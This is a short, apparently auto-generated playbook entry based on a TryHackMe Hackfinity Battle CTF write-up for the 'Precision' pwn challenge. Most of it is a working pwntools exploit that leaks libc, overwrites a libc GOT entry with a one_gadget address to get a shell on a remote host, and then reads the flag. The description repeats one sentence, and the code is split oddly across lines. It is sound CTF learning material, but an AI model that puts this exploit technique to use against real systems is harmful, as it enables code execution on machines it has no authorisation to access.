# Precision

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-856F1E322FAA4288`
> Repository: url/www-ztz0-com-547a25f085
> Original path: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/precision
> Source: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/precision
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Unknown
**Difficulty:** 

## Description

Another solution to call the one gadget without meet the constraints (only works on remote).

## Concept

Another solution to call the one gadget without meet the constraints (only works on remote).

## Objective

Reproduce the documented solution for Precision and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bonus

## Tools

python, gdb, file

## Phases

### analysis: Bonus

Another solution to call the one gadget without meet the constraints (only works on remote).

```python
from
 pwn 
import
 *

binary 
=
 './precision'

context
.
log_level 
=
 'debug'

context
.
binary 
=
 binary

e 
=
 ELF
(binary)

# r = process(binary)

r 
=
 remote
(
'{target_ip}'
, 
9004
)

libc 
=
 ELF
(
'./libc.so.6'
)

r
.
recvuntil
(
b
'Coordinates: '
)

leak 
=
 r
.
recvline
().
strip
()

leak 
=
 int
(leak, 
16
)

log
.
info
(
f
'Leak: 
{
hex
(leak)
}
'
)

libc_base 
=
 leak 
-
 libc
.
symbols
[
'_IO_2_1_stdout_'
]

log
.
info
(
f
'Libc base: 
{
hex
(libc_base)
}
'
)

libc
.
address 
=
 libc_base

one_gadget 
=
 libc_base 
+
 0x
10DBCA

got 
=
 libc_base 
+
 (
0x
7ffff7fac0b8
 -
 0x
7ffff7d93000
)

r
.
sendlineafter
(
b
'>> '
, 
str
(got).
encode
())

r
.
send
(
p64
(one_gadget))

r
.
sendlineafter
(
b
'>> '
, 
str
(got).
encode
())

r
.
send
(
p64
(one_gadget))

r
.
sendline
(
b
'cat flag.txt'
)
 

r
.
interactive
()
```

## Source

- Repository: `url/www-ztz0-com-547a25f085`
- Path: `https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/precision`
- Commit: ``
- URL: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/precision
- Source: https://www.ztz0.com/writeups/2025/tryhackme-hackfinity-battle/pwn/precision/

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
